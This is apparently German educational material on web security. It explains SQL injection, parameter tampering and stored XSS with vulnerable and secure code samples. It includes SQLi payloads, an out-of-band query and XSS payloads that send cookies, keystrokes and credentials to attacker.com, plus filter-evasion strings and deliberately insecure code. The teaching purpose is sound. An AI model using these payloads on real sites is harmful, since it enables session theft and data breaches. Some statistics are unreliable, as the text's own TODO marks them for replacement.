# THEORETISCHE MATERIALIEN ZU CYBER-SECURITY-KONZEPTEN

**Willkommen zum theoretischen Teil dieser Studie.**
In diesem Abschnitt erhalten Sie eine Einführung in zentrale sicherheitsrelevante Konzepte der Webanwendungsentwicklung. Ziel ist es, ein grundlegendes Verständnis für typische Schwachstellen wie SQL-Injection, Broken Access Control und Cross-Site Scripting (XSS) zu entwickeln.

---

## MODUL 1: SQL INJECTION

### 1.1 Bedrohungslage und Relevanz

SQL Injection (SQLi) zählt seit Jahrzehnten zu den gefährlichsten Schwachstellen in Webanwendungen. Im OWASP Top 10-Ranking von 2021 ist Injection (einschließlich SQL Injection) auf Platz 3 gelistet. Die Statistiken untermauern die Notwendigkeit von Sicherheitsmaßnahmen gegen dieses Angriffsmuster:

- **Verbreitung**: Laut aktuellen Sicherheitsberichten sind etwa 8% aller getesteten Webanwendungen anfällig für SQL Injection
- **Kosten**: Die durchschnittlichen Kosten einer Datenpanne durch SQL Injection werden auf 4,6 Millionen Euro geschätzt
- **Erfolgsquote**: Bei gezielten Angriffen liegt die Erfolgsquote bei 65%, wenn keine speziellen Schutzmaßnahmen implementiert sind

Besonders besorgniserregend: Trotz der langjährigen Bekanntheit dieser Schwachstelle taucht sie immer wieder in neuen Anwendungen auf, selbst in Enterprise-Umgebungen.

### 1.2 Grundlegendes Konzept der SQL Injection

SQL Injection ist ein Angriff, bei dem ein Angreifer schädlichen SQL-Code in Eingabefelder einer Webanwendung einfügt. Diese Eingaben werden dann vom Backend-System ungeprüft in eine SQL-Abfrage eingebaut und ausgeführt.

#### Technische Grundlagen

Um SQL Injection zu verstehen, müssen wir zunächst die Grundlagen von Datenbankabfragen betrachten:

```sql
-- Einfache SQL-Abfrage zum Abrufen von Benutzerdaten
SELECT * FROM users WHERE username = 'normaluser' AND password = 'secretpassword'
```

In einer typischen Webanwendung wird diese Abfrage dynamisch aus Benutzereingaben konstruiert:

```javascript
// Unsichere Implementierung in JavaScript/Node.js
const username = req.body.username;
const password = req.body.password;
const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
```

**Das Problem:** Wenn ein Angreifer speziell gestaltete, schädliche Eingaben macht, kann die SQL-Abfrage so manipuliert werden, dass die ursprüngliche Funktionalität umgangen wird und ungewünschter Output bzw. ungewünschte Funktionalität den Angreifern gewährt wird.

#### Beispiel eines Login-Bypasses

Wenn ein Angreifer folgendes im Benutzernamenfeld eingibt:
```
admin' --
```
Resultiert daraus folgende SQL-Abfrage:
```sql
SELECT * FROM users WHERE username = 'admin' -- ' AND password = 'egal'
```

Die zwei Bindestriche (`--`) markieren in SQL den Beginn eines Kommentars. Alles nach diesem Kommentar wird vom Datenbanksystem ignoriert. Daher wird die Passwortprüfung umgangen.

### 1.3 Arten von SQL Injection-Angriffen

#### 1.3.1 In-Band SQL Injection
Der Angreifer nutzt denselben Kommunikationskanal für die Ein- und Ausgabe der Daten.

- **Error-based**: Der Angreifer provoziert Datenbankfehler, um daraus Informationen über die Datenbankstruktur zu gewinnen.
  ```
  ' OR (SELECT 1 FROM non_existent_table) = '1
  ```

- **UNION-based**: Der Angreifer verwendet den UNION-Operator, um eigene Abfragen einzuschleusen und Ergebnisse mit denen der legitimen Abfrage zu kombinieren.
  ```
  ' UNION SELECT username, password FROM users-- -
  ```

#### 1.3.2 Blind SQL Injection
Die Anwendung zeigt keine direkten Ergebnisse an, der Angreifer muss durch Beobachtung von Reaktionen Rückschlüsse ziehen.

- **Boolean-based**: Der Angreifer verändert die Anfrage so, dass sie unterschiedliche Rückgabeverhalten bei wahr oder falsch zeigt.
  ```
  ' OR (SELECT SUBSTRING(username,1,1) FROM users WHERE id=1)='a'-- -
  ```

- **Time-based**: Die Abfrage wird so verändert, dass bei bestimmten Bedingungen eine zeitliche Verzögerung auftritt, um Informationen abzuleiten.

  ```
  ' OR IF(SUBSTRING(username,1,1)='a',SLEEP(5),0)-- -
  ```

#### 1.3.3 Out-of-band SQL Injection
Der Angreifer nutzt externe Kanäle (z. B. DNS oder HTTP), um Daten aus der Datenbank abzuleiten, wenn klassische Methoden nicht funktionieren.

  ```
  ' OR (SELECT LOAD_FILE(CONCAT('\\\\',username,'.attacker.com\\share\\a.txt')) FROM users WHERE id=1)-- -
  ```

### 1.4 Auswirkungen von SQL Injection

#### Datenschutzverletzungen
Wenn Angreifer einen erfolgreichen Angriff ausführen, können sie unbefugten Zugriff auf sensible Daten erlangen. Dazu zählen beispielsweise Zugangsdaten, personenbezogene Daten und Zahlungsdaten. Sollten Angreifende Union-Based SQL Injection Angriffe erfolgreich durchführen, besteht die Möglichkeit, dass diese sämtliche Datenbankeinträge extrahieren können, die in enormen Datenleaks resultieren können. 

#### Datenbankmanipulation
Bei fehlender Validierung der SQL-Statements könnten Angreifende Datenbankmanipulationen durchführen. Mögliche Resultate eines solchen erfolgreichen Angriffs, können das Einfügen, Aktualisieren oder Löschen von Datensätzen sein. Neben Bedenken der Datenintegrität können Angreifende, je nach Aufbau des Systems, auf diese Weise auch die Erstellung gefälschter Benutzerkonten mit Administratorrechten durchführen, um umfassende Berechtigungen in der Applikation zu gewinnen und dort möglichen, weiteren Schaden durchzuführen. Ein langfristiger unautorisierter Zugriff auf das System kann ermöglicht werden.

#### Reputationsschäden und rechtliche Folgen
Neben technischer Schäden führen erfolgreiche Angriffe oft zu erheblichen Imageschäden für das betroffene Unternehmen. Das Vertrauen in die technische Kompetenz des Unternehmens sinkt. 
Darüber hinaus können im Bezug auf die Datenschutz-Grundverordnung (DSGVO) rechtliche Konsequenzen entstehen. Diese sieht für Verstöße gegen Datenschutzauflagen Geldstrafen von bis zu 20 Millionen Euro bzw. bis zu 4% des weltweiten Jahresumsatzes vor. Zusätzlich können Kosten für Sicherheitsaudits, Systemausfall- und wiederherstellung und die Benachrichtigung betroffener Kunden entstehen.

### 1.5 Notwendiges Hintergrundwissen
Um die Funktionsweise von SQL-Injection-Angriffen zu adäquat zu verstehen, ist ein grundlegendes Verständnis der SQL-Syntax, der Funktionsweise von Webanwendungen und dem HTT-Protokoll notwendig. In einem Realsystem müssen besonders komplexe Strukturen und die spezifischen Besonderheiten verschiedener Datenbanksystemen berücksichtigt werden.

#### SQL-Grundlagen
- **Abfragestruktur**: SELECT, FROM, WHERE, ORDER BY, GROUP BY
- **Logische Operatoren**: AND, OR, NOT
- **Stringfunktionen**: CONCAT, SUBSTRING
- **Kommentarsyntax**: `--`, `#`, `/* */`

#### Datenbankspezifische Unterschiede
Die konkrete Syntax und das Verhalten von SQL-Systemen können je nach verwendetem Datenbanksystem variieren. Ein Beispiel dafür ist die Syntax für Kommentare.
- **MySQL**: Verwendet `--` oder `#` für Kommentare
- **MS SQL**: Verwendet `--` oder `/* */`
- **Oracle**: Verwendet `--`
- **PostgreSQL**: Verwendet `--` oder `/* */`

#### HTTP und Webanwendungen
Ein grundlegendes Verständnis der Funktionsweise von Webanwendungen und der zugrundeliegenden HTTP-Kommunikation ist ebenfalls essenziell. Webanwendungen basieren in der Regel auf dem Client-Server-Modell, bei dem der Client – meist ein Webbrowser – über HTTP-Anfragen mit dem Server kommuniziert. Bei der Interaktion mit Formularen, etwa zur Anmeldung oder Dateneingabe, werden Benutzereingaben in Form von HTTP-Requests an den Server übermittelt.

Insbesondere im Kontext der Authentifizierung ist es wichtig zu verstehen, wie Anmeldeinformationen verarbeitet und überprüft werden. Diese Informationen werden häufig direkt in SQL-Abfragen eingebunden, wodurch bei unzureichender Validierung der Eingaben potenzielle Einfallstore für SQL-Injection entstehen können.

### 1.6 Präventionsmaßnahmen gegen SQL Injection
https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html

#### 1.6.1 Parameterisierte Abfragen (Prepared Statements)
Um einen effektiven Schutz vor SQL-Injection-Angriffen zu gewährleisten, wird der Einsatz von sicheren Programmierpraktiken erfordert. Besondere Priorität hat hierbei das Verständnis darüber, wie Benutzereingaben verarbeitet werden. Zu den bewährten Best-Practices zählt hierbei die Verwendung von Parametrischen Abfragen bzw. Prepared Statements.
Anstatt Benutzereinagben direkt in die SQL-Abfragen einzubinden, wird das Risiko einer Manipulation reduziert, in dem die vorbereiteten Anweisungen Platzhalter für die Eingaben verwenden. Dadurch wird verhindert, dass Eingaben als ausführbare, schädliche SQL-Eingaben interpretiert werden.

Hier eine vereinfachte Implementierung in Javascript:
```javascript
// Sichere Implementierung mit Node.js und PostgreSQL
const { Pool } = require('pg');
const pool = new Pool();

async function getUser(username, password) {
  const result = await pool.query(
    'SELECT * FROM users WHERE username = $1 AND password = $2',
    [username, password]
  );
  return result.rows[0];
}
```

#### 1.6.2 Object-Relational Mapping
ORM-Bibliotheken wie Sequelize oder Prisma abstrahieren den direkten Zugriff auf die Datenbank und bieten stattdessen eine objektorientierte Schnittstelle. Das Risiko von SQLi wird dadurch verringert, da die Bibliotheken intern mit vorbereiteten Abfragen (Prepared Statements) arbeiten. Trotzdem müssen Entwickler bewusst mit den Methoden umgehen und vor allem auf die Verwendung von rohen Abfragen (Raw Queries) verzichten, um die Sicherheitsvorteile der ORM-Schicht nutzen zu können.

```javascript
// Sichere Implementierung mit Sequelize
const { User } = require('./models');

async function getUser(username, password) {
  return await User.findOne({
    where: {
      username,
      password
    }
  });
}
```

#### 1.6.3 Stored Procedures
Unter "Stored Procedures" versteht man vordefinierte, serverseitige SQL-Funktionen, die in der Datenbank selbst gespeichert werden. Da diese Abfragen keine dynamisch generierten SQL-Abfragen enthalten und Eingabewerte typischerweise als Parameter übergeben werden, sind sie weitgehend gegen SQL Injection geschützt. Der Code ruft das gespeicherte Prozedere mit den mitgegebenen Parametern auf.
```sql
-- Beispiel in PostgreSQL
CREATE OR REPLACE FUNCTION get_user(p_username TEXT, p_password TEXT)
RETURNS TABLE(id INT, username TEXT) AS $$
BEGIN
  RETURN QUERY
  SELECT id, username
  FROM users
  WHERE username = p_username AND password = p_password;
END;
$$ LANGUAGE plpgsql;
```
```js
// Aufruf der Stored Procedure aus Node.js
const { Pool } = require('pg');
const pool = new Pool();

async function getUser(username, password) {
  const result = await pool.query(
    'SELECT * FROM get_user($1, $2)',
    [username, password]
  );
  return result.rows[0];
}
```
#### 1.6.4 Least Privilege-Prinzip
Das Prinzip der minimalen Rechte ist ein zentrales Element jeder Sicherheitsstrategie. Accounts jeder Art sollen nur jene Rechte erhalten, die tatsächlich notwendig sind. Zum Beispiel sollen Konten, die für Leseoperationen verwendet werden, keinerlei Schreibrechte besitzen und nur auf nötige Datenbanken bzw. Funktionsweisen Zugriff haben.

#### 1.6.5 Allow-list Input Validation
Anstatt jede Eingabe durch eine Blacklist zu validieren und schädliche Eingaben herauszufiltern, verfolgt "Allow-listing" den genau umgekehrten Ansatz. Nur erlaubte Werte werden in der Funktionsweise erlaubt - diese Methode ist wesentlich robuster und besser zu konrollieren. Diese Methode ist besonders für die Absicherung von API-Endpunkten mit vordefinierten Parametern geeignet.

Ein vereinfachtes, nicht praxis-nahes Beispiel könnte wie folgt aussehen:
```js
// Beispiel für eine Allow-list: Nur bestimmte Rollen sind gültig
const allowedRoles = ['user', 'admin', 'moderator'];

function validateRole(input) {
  return allowedRoles.includes(input);
}

// Anwendung
const userRole = req.body.role;
if (!validateRole(userRole)) {
  return res.status(400).json({ error: 'Ungültige Rolle' });
}
```

### 1.7 Best Practices für Entwickler

- Parameterisierte Abfragen oder ORMs verwenden
→ Prepared Statements vermeiden SQL-Injection durch automatisches Escaping.

- Mehrschichtige Validierung implementieren (Client und Server)
→ Serverseitige Validierung schützt die Anwendung, clientseitige verbessert die Usability.

- Detaillierte Fehlermeldungen in Produktionsumgebungen unterdrücken
→ Verhindert die Preisgabe sensibler Informationen über die Systemarchitektur.

- Minimale Berechtigungen für Datenbanknutzer (Least Privilege)
→ Trennung von Lese-/Schreibrechten reduziert die Auswirkungen bei Kompromittierung.

- Regelmäßige Sicherheitsaudits und Penetrationstests durchführen
→ Sicherheitslücken frühzeitig erkennen und beheben, bevor sie ausgenutzt werden.



---



## MODUL 2: BROKEN ACCESS CONTROL - PARAMETER TAMPERING

### 2.1 Bedrohungslage und Relevanz

Broken Access Control führt seit 2021 die OWASP Top 10 Liste an und ist damit aktuell die gefährlichste Sicherheitslücke in Webanwendungen. Parameter Tampering ist eine spezifische Technik, die bei Broken Access Control häufig zum Einsatz kommt.

- **Verbreitung**: 94% der getesteten Anwendungen wiesen laut OWASP mindestens eine Form von Broken Access Control auf
- **Erfolgsrate**: Die durchschnittliche Erfolgsrate bei Angriffen liegt bei 43%
- **Wirtschaftliche Auswirkungen**: Besonders E-Commerce- und Finanzanwendungen sind betroffen, mit Schäden in Millionenhöhe
<!--TODO: Zahlen durch jede von OWASP ersetzen -->
https://owasp.org/Top10/de/A01_2021-Broken_Access_Control/

Im Gegensatz zu komplexeren Angriffen benötigt Parameter Tampering oft nur grundlegende technische Fähigkeiten, was es zu einer häufig eingesetzten Technik macht.

### 2.2 Grundlegendes Konzept des Parameter Tampering

Parameter Tampering ist ein Angriff, bei dem ein Angreifer HTTP-Anfrageparameter modifiziert, um Zugriffsbeschränkungen zu umgehen oder das Systemverhalten zu manipulieren. Statt komplexe Schwachstellen auszunutzen, werden einfach die vom Client gesendeten Parameter verändert.

#### Die Client-Server-Kommunikation verstehen

In einer typischen Webanwendung werden Parameter auf verschiedenen Wegen übertragen:

1. **URL-Parameter (Query-String)**: `https://shop.example.com/products?id=42&category=electronics`
2. **Formular-Daten (POST-Body)**: Daten, die im Body einer HTTP-POST-Anfrage gesendet werden
3. **JSON-Daten**: Strukturierte Daten in API-Anfragen
4. **Cookies**: Clientseitig gespeicherte Daten, die mit jeder Anfrage gesendet werden
5. **HTTP-Header**: Zusätzliche Metadaten der Anfrage

#### Das grundlegende Problem

Der fundamentale Fehler bei Anwendungen mit Parameter-Tampering-Schwachstellen ist, dass sie dem Client zu sehr vertrauen. In einer sicheren Architektur sollte der Server alle entscheidenden Berechnungen und Validierungen durchführen, da der Client als nicht vertrauenswürdig gilt.

Ein typisches Beispiel in JavaScript:

```javascript
// UNSICHER: Berechnung des Endpreises im Client-Code
function calculateTotal() {
  const itemPrice = parseFloat(document.getElementById('price').value);
  const quantity = parseInt(document.getElementById('quantity').value);
  const discount = parseFloat(document.getElementById('discount').value);
  
  const total = itemPrice * quantity - discount;
  document.getElementById('total').value = total.toFixed(2);
}
```

Bei diesem Ansatz kann ein Angreifer die Client-Seite manipulieren, um beispielsweise einen höheren Rabatt einzutragen, bevor die Daten an den Server gesendet werden.

### 2.3 HTTP-Grundlagen für Parameter Tampering

#### HTTP-Anfragen und -Antworten

Eine HTTP-Anfrage besteht aus:
- **Methode** (GET, POST, PUT, DELETE, etc.)
- **URL** (inkl. Query-Parameter)
- **Header** (Meta-Informationen)
- **Body** (bei POST, PUT, etc.)

Beispiel einer GET-Anfrage:
```
GET /products?id=42 HTTP/1.1
Host: www.example.com
User-Agent: Mozilla/5.0
Cookie: session=abc123
```

Beispiel einer POST-Anfrage:
```
POST /apply-discount HTTP/1.1
Host: www.example.com
Content-Type: application/json
Content-Length: 43

{"coupon_code":"SALE10","discount_value":10}
```

#### Tools für Parameter Tampering

**Browser Developer Tools**:
- Network-Tab zum Analysieren von Anfragen
- Erneutes Senden modifizierter Anfragen

**Proxy-Tools**:
- Burp Suite (Industriestandard)
- OWASP ZAP (Open Source Alternative)
- Charles Proxy
- Fiddler

Diese Tools erlauben es, HTTP-Anfragen abzufangen, zu analysieren und zu modifizieren, bevor sie an den Server gesendet werden.

### 2.4 Arten von Parameter-Tampering-Angriffen

#### 2.4.1 Preismanipulation
Manipulation von Preisen, Rabatten oder Mengen im E-Commerce:

```javascript
// UNSICHER: Server vertraut Client-Daten
app.post('/checkout', (req, res) => {
  const { items, couponCode, discountValue } = req.body;
  let total = 0;
  
  for (const item of items) {
    total += item.price * item.quantity;
  }
  
  // Rabatt direkt vom Client übernehmen ohne Überprüfung
  total -= discountValue;
  
  // Bestellung mit manipuliertem Preis erstellen
  createOrder(req.user.id, items, total);
});
```

#### 2.4.2 Horizontale Zugriffsverletzung
Zugriff auf Daten anderer Benutzer auf gleicher Berechtigungsstufe:

```javascript
// UNSICHER: Keine Überprüfung, ob der Benutzer die angefragte Ressource sehen darf
app.get('/api/orders/:orderId', (req, res) => {
  const orderId = req.params.orderId;
  
  // Fehlende Prüfung, ob der aktuelle Benutzer Zugriff auf diese Bestellung haben sollte
  db.getOrder(orderId)
    .then(order => res.json(order))
    .catch(err => res.status(500).json({ error: err.message }));
});
```

#### 2.4.3 Vertikale Zugriffsverletzung
Erlangung höherer Berechtigungen:

```javascript
// UNSICHER: Rolleninformation im Client gespeichert
app.get('/api/admin/users', (req, res) => {
  // Rolle aus Client-Cookie ohne Verifizierung übernommen
  const userRole = req.cookies.role;
  
  if (userRole === 'admin') {
    db.getAllUsers()
      .then(users => res.json(users))
      .catch(err => res.status(500).json({ error: err.message }));
  } else {
    res.status(403).json({ error: 'Forbidden' });
  }
});
```

#### 2.4.4 Feature-/Funktionsmanipulation
Umgehung von Einschränkungen oder Freischaltung von Premium-Features:

```javascript
// UNSICHER: Feature-Flag-Steuerung im Client
app.post('/api/export-data', (req, res) => {
  const { format, isPremiumExport } = req.body;
  
  // Premium-Feature-Flag direkt vom Client übernommen
  if (isPremiumExport) {
    // Umfangreicher Export mit allen Daten
    exportFullData(format).then(data => res.json(data));
  } else {
    // Eingeschränkter Export
    exportLimitedData(format).then(data => res.json(data));
  }
});
```

### 2.5 Auswirkungen von Parameter Tampering

#### Finanzielle Verluste
- Rabatt-Manipulation in E-Commerce-Anwendungen
- Umgehung von Zahlungen für Premium-Features
- Besonders problematisch bei hochpreisigen Produkten oder B2B-Portalen

#### Datenschutzverletzungen
- Zugriff auf personenbezogene Daten anderer Nutzer
- Mögliche DSGVO-Verstöße mit entsprechenden Bußgeldern
- Reputationsschäden und Vertrauensverlust

#### Geschäftsprozessmanipulation
- Manipulation von Lieferadressen
- Umgehung von Genehmigungsworkflows
- Unbefugte Aktionen im Namen anderer Benutzer

#### Eskalation von Berechtigungen
- Erlangung von Administratorrechten
- Zugriff auf interne Systemfunktionen
- Mögliche komplette Systemkompromittierung

### 2.6 Notwendiges Hintergrundwissen

#### HTTP- und Webgrundlagen
- **Client-Server-Modell**: Wie Webanwendungen kommunizieren
- **Stateless-Protokoll**: HTTP ist zustandslos, Zustand wird über Cookies/Session-Token verwaltet
- **Browser-Entwicklertools**: Wie man HTTP-Verkehr analysiert

#### API-Design und Authentifizierung
- **RESTful API-Prinzipien**: Ressourcen, Operationen und Status-Codes
- **Token-basierte Authentifizierung**: JWT, OAuth, Session-Cookies
- **Zustandsverwaltung**: Wie Webanwendungen Benutzerzustand tracken

#### JavaScript und DOM
- **Event-basierte Programmierung**: Wie Frontend-Code auf Benutzeraktionen reagiert
- **AJAX und Fetch-API**: Wie moderne Webanwendungen mit dem Server kommunizieren
- **React/Angular/Vue**: Wie moderne Frontend-Frameworks funktionieren

### 2.7 Präventionsmaßnahmen gegen Parameter Tampering

#### 2.7.1 Serverseitige Validierung
Niemals Client-Daten ohne Überprüfung vertrauen:

```javascript
// SICHER: Serverseitige Überprüfung des Rabattwerts
app.post('/apply-discount', (req, res) => {
  const { couponCode } = req.body;
  
  // Rabatt aus der Datenbank holen, nicht vom Client
  db.getCoupon(couponCode)
    .then(coupon => {
      if (!coupon || coupon.expired) {
        return res.status(400).json({ error: 'Invalid or expired coupon' });
      }
      
      // Rabatt aus der Datenbank verwenden
      const discountValue = coupon.value;
      
      // Rabatt anwenden und Ergebnis zurückgeben
      res.json({ success: true, discount: discountValue });
    })
    .catch(err => res.status(500).json({ error: err.message }));
});
```

#### 2.7.2 Ressourcenbasierte Autorisierung
Überprüfung der Berechtigung für jede angefragte Ressource:

```javascript
// SICHER: Überprüfung, ob der Benutzer Zugriff auf die Ressource haben sollte
app.get('/api/orders/:orderId', async (req, res) => {
  const orderId = req.params.orderId;
  const userId = req.user.id; // vom Auth-Middleware gesetzt
  
  try {
    // Prüfen, ob der Benutzer Zugriff auf diese Bestellung hat
    const hasAccess = await authService.canAccessOrder(userId, orderId);
    
    if (!hasAccess) {
      return res.status(403).json({ error: 'Forbidden' });
    }
    
    const order = await db.getOrder(orderId);
    res.json(order);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});
```

#### 2.7.3 Sichere Session-Verwaltung
Geschützte, serverseitige Speicherung von Benutzerstatus:

```javascript
// SICHER: Rolleninformation aus der Datenbank, nicht vom Client
app.get('/api/admin/users', async (req, res) => {
  const userId = req.user.id; // vom Auth-Middleware gesetzt
  
  try {
    // Rolle aus der Datenbank holen, nicht vom Client
    const user = await db.getUserById(userId);
    
    if (user.role !== 'admin') {
      return res.status(403).json({ error: 'Forbidden' });
    }
    
    const users = await db.getAllUsers();
    res.json(users);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});
```

#### 2.7.4 Parameter-Verschlüsselung und digitale Signaturen
Für besonders kritische Parameter:

```javascript
// SICHER: Signierte Parameter für kritische Werte
const crypto = require('crypto');

function createSignedParams(params) {
  const data = JSON.stringify(params);
  const hmac = crypto.createHmac('sha256', process.env.API_SECRET);
  const signature = hmac.update(data).digest('hex');
  
  return {
    data: params,
    signature
  };
}

function verifySignedParams(params, signature) {
  const data = JSON.stringify(params);
  const hmac = crypto.createHmac('sha256', process.env.API_SECRET);
  const expectedSignature = hmac.update(data).digest('hex');
  
  return crypto.timingSafeEqual(
    Buffer.from(signature, 'hex'),
    Buffer.from(expectedSignature, 'hex')
  );
}
```

#### 2.7.5 Rate Limiting und Anomalieerkennung
Erkennung ungewöhnlicher Anfragemuster:

```javascript
// SICHER: Rate Limiting für API-Endpunkte
const rateLimit = require('express-rate-limit');

const apiLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 Minuten
  max: 100, // 100 Anfragen pro Fenster
  standardHeaders: true,
  legacyHeaders: false,
  message: { error: 'Too many requests, please try again later.' }
});

// Rate Limiting für API-Endpunkte anwenden
app.use('/api/', apiLimiter);
```

### 2.8 Best Practices für Entwickler

- Robuste Autorisierungsarchitektur mit klaren Rollen und Rechten implementieren
→ Trennung von Benutzerrollen und Berechtigungen verhindert ungewollte Zugriffe.

- Alle Eingaben serverseitig validieren – unabhängig von der Client-Validierung
→ Nur serverseitige Validierung schützt zuverlässig vor Manipulation.

- Kritische Berechnungen wie Preise und Rabatte ausschließlich serverseitig durchführen
→ Verhindert Manipulation durch modifizierte Client-Anfragen.

- Prinzip der geringsten Berechtigung (Least Privilege) umsetzen
→ Nutzer erhalten nur Zugriff auf Funktionen und Daten, die sie wirklich benötigen.

- Kontextabhängige Autorisierung implementieren
→ Berücksichtigung von Faktoren wie Zeit, Standort oder Gerät erhöht die Sicherheit.

---

## MODUL 3: STORED CROSS-SITE SCRIPTING (XSS)

### 3.1 Bedrohungslage und Relevanz

Cross-Site Scripting (XSS) gehört seit Jahren zu den gefährlichsten Schwachstellen im Web. In der OWASP Top 10-Liste von 2021 ist XSS als Teil der breiteren Kategorie "Injection" auf Platz 3 gelistet.

- **Verbreitung**: Etwa 75% der Webanwendungen sind laut aktuellen Sicherheitsstudien anfällig für mindestens eine Form von XSS
- **Angriffsvolumen**: XSS-Angriffe machen etwa 40% aller erfassten Webangriffe aus
- **Besonders gefährdet**: Social-Media-Plattformen, Foren, E-Commerce-Websites und andere Anwendungen mit nutzergenerierten Inhalten

Stored XSS (persistentes XSS) ist besonders gefährlich, da der schädliche Code dauerhaft in der Datenbank gespeichert wird und jeden Benutzer betrifft, der die betroffene Seite besucht.

### 3.2 Grundlegendes Konzept des Stored XSS

Stored Cross-Site Scripting ist ein Angriff, bei dem ein Angreifer schädlichen JavaScript-Code in eine Website einschleust, der dauerhaft gespeichert wird (typischerweise in einer Datenbank). Dieser Code wird dann bei jedem Aufruf der betroffenen Seite im Browser der Besucher ausgeführt.

#### Der Angriffsablauf

1. Der Angreifer findet ein Eingabefeld, das Benutzereingaben speichert und später anzeigt (z.B. Kommentare, Profilbeschreibungen, Produktbewertungen)
2. Der Angreifer fügt schädlichen JavaScript-Code ein, der vom System nicht ausreichend gefiltert wird
3. Der Code wird in der Datenbank gespeichert
4. Wenn andere Benutzer die Seite besuchen, wird der gespeicherte Code vom Server an den Browser gesendet
5. Der Browser führt den JavaScript-Code aus, ohne zu erkennen, dass er schädlich ist

#### Unterschied zu anderen XSS-Typen

- **Stored XSS (Persistent)**: Code wird dauerhaft gespeichert und betrifft alle Besucher
- **Reflected XSS (Non-Persistent)**: Code wird nur über URL-Parameter oder Formularfelder reflektiert und erfordert, dass das Opfer auf einen präparierten Link klickt
- **DOM-based XSS**: Schwachstelle liegt im clientseitigen JavaScript und verändert das DOM ohne Serverinteraktion

### 3.3 Browser-Sicherheitsmodell und JavaScript-Ausführungskontext

#### Same-Origin-Policy (SOP)

Die Same-Origin-Policy ist ein grundlegendes Sicherheitskonzept in Browsern, das verhindert, dass JavaScript einer Website auf Ressourcen einer anderen Domain zugreift. Eine Origin besteht aus:
- Protokoll (http, https)
- Domain (example.com)
- Port (standardmäßig 80 für HTTP, 443 für HTTPS)

**Warum XSS die SOP umgeht**: Da der eingeschleuste Code Teil der Website wird, hat er dieselbe Origin und damit alle Berechtigungen legitimer Skripte dieser Website.

#### JavaScript-Ausführungskontext

Wenn JavaScript in einem Browser ausgeführt wird, hat es Zugriff auf:

- **DOM (Document Object Model)**: Zugriff auf alle HTML-Elemente und deren Eigenschaften
- **Cookies**: Zugriff auf nicht-HttpOnly-Cookies der Domain
- **LocalStorage/SessionStorage**: Clientseitige Datenspeicherung
- **Browser-APIs**: Geolocation, Kamera, Mikrofon (mit Benutzererlaubnis)
- **Netzwerkkommunikation**: AJAX-Anfragen an die gleiche Origin oder bei konfigurierten CORS-Headers auch an andere Domains

**Kritische JavaScript-Funktionen bei XSS**:
- `document.cookie`: Zugriff auf Cookies (außer HttpOnly-Cookies)
- `XMLHttpRequest`/`fetch`: Senden von Daten an Angreifer-Server
- `localStorage`/`sessionStorage`: Zugriff auf gespeicherte Daten
- `document.location`: Umleitung des Benutzers auf schädliche Seiten

### 3.4 Einbettung von Schadcode und Angriffsvektoren

#### Typische Einfügepunkte für XSS

1. **HTML-Kontext**: Direktes Einfügen von `<script>`-Tags
   ```html
   <div>Benutzereingabe: <script>alert('XSS');</script></div>
   ```

2. **HTML-Attribute**: Injection in Attributwerte
   ```html
   <img src="x" onerror="alert('XSS');">
   ```

3. **JavaScript-Kontext**: Direktes Einfügen in JavaScript-Strings
   ```html
   <script>
     var username = "Benutzer"; // Normal
     var username = "Benutzer"; alert('XSS'); // Manipuliert
   </script>
   ```

4. **URL-Attribute**: JavaScript-URLs
   ```html
   <a href="javascript:alert('XSS')">Klick mich</a>
   ```

5. **CSS-Kontext**: In einigen Fällen auch in CSS
   ```html
   <style>
     body { background-image: url('javascript:alert("XSS")'); }
   </style>
   ```

#### Typische XSS-Payloads

1. **Einfache Nachweis-Payloads**:
   ```html
   <script>alert('XSS')</script>
   ```

2. **Cookie-Diebstahl**:
   ```html
   <script>
     fetch('https://attacker.com/steal?cookie=' + encodeURIComponent(document.cookie));
   </script>
   ```

3. **Session-Hijacking**:
   ```html
   <script>
     document.write('<img src="https://attacker.com/steal?cookie=' + 
     encodeURIComponent(document.cookie) + '" style="display:none">');
   </script>
   ```

4. **Keylogger**:
   ```html
   <script>
     document.addEventListener('keydown', function(e) {
       fetch('https://attacker.com/keys?key=' + e.key);
     });
   </script>
   ```

5. **Phishing durch DOM-Manipulation**:
   ```html
   <script>
     document.body.innerHTML = `
       <div class="login-form">
         <h2>Bitte erneut anmelden</h2>
         <form action="https://attacker.com/steal">
           <input name="username" placeholder="Benutzername">
           <input name="password" type="password" placeholder="Passwort">
           <button>Anmelden</button>
         </form>
       </div>
     `;
   </script>
   ```

### 3.5 Technische Ursachen für XSS-Schwachstellen

#### Unsichere Ausgabe von Benutzereingaben

Die häufigste Ursache für XSS ist die direkte Ausgabe nicht-validierter und nicht-bereinigter Benutzereingaben:

```javascript
// UNSICHER: Direkte Ausgabe von Benutzereingaben
document.getElementById('comment-section').innerHTML += userComment;
```

In serverseitigem JavaScript (Node.js):

```javascript
// UNSICHER: Direkte Ausgabe in einer Express.js-Anwendung
app.get('/profile/:username', (req, res) => {
  const username = req.params.username;
  res.send(`<h1>Profil von ${username}</h1>`);
});
```

#### Umgehung von Filtern und Escaping

Angreifer nutzen oft Techniken, um Filter zu umgehen:

- **Obfuskation**: `<scr ipt>alert('XSS')</scr ipt>`
- **Entitäten-Kodierung**: `&lt;script&gt;alert('XSS')&lt;/script&gt;`
- **Base64-Kodierung**: `<script>eval(atob('YWxlcnQoJ1hTUycpOw=='))</script>`
- **Event-Handler**: `<img src="x" onerror="alert('XSS')">`
- **Eingebettete Protokolle**: `<img src="javascript:alert('XSS')">`

#### Unsichere Framework-Nutzung

Selbst moderne Frameworks können XSS-anfällig sein, wenn falsch eingesetzt:

```javascript
// UNSICHER: React mit dangerouslySetInnerHTML ohne Sanitization
function Comment({ comment }) {
  return <div dangerouslySetInnerHTML={{ __html: comment }} />;
}

// UNSICHER: Angular mit bypassSecurityTrustHtml
@Component({
  template: `<div [innerHTML]="comment | safeHtml"></div>`
})
export class CommentComponent {
  // ...mit einem unsicheren Pipe, der DomSanitizer umgeht
}

// UNSICHER: Vue.js mit v-html
<div v-html="userComment"></div>
```

### 3.6 Auswirkungen von Stored XSS

#### Diebstahl von Daten
- Zugriff auf Cookies und Session-Tokens
- Abgreifen sensibler Daten aus dem DOM (persönliche Infos, Kreditkartendaten)
- Abfangen von Formulareingaben (Anmeldedaten, persönliche Informationen)

#### Account-Übernahme und Session-Hijacking
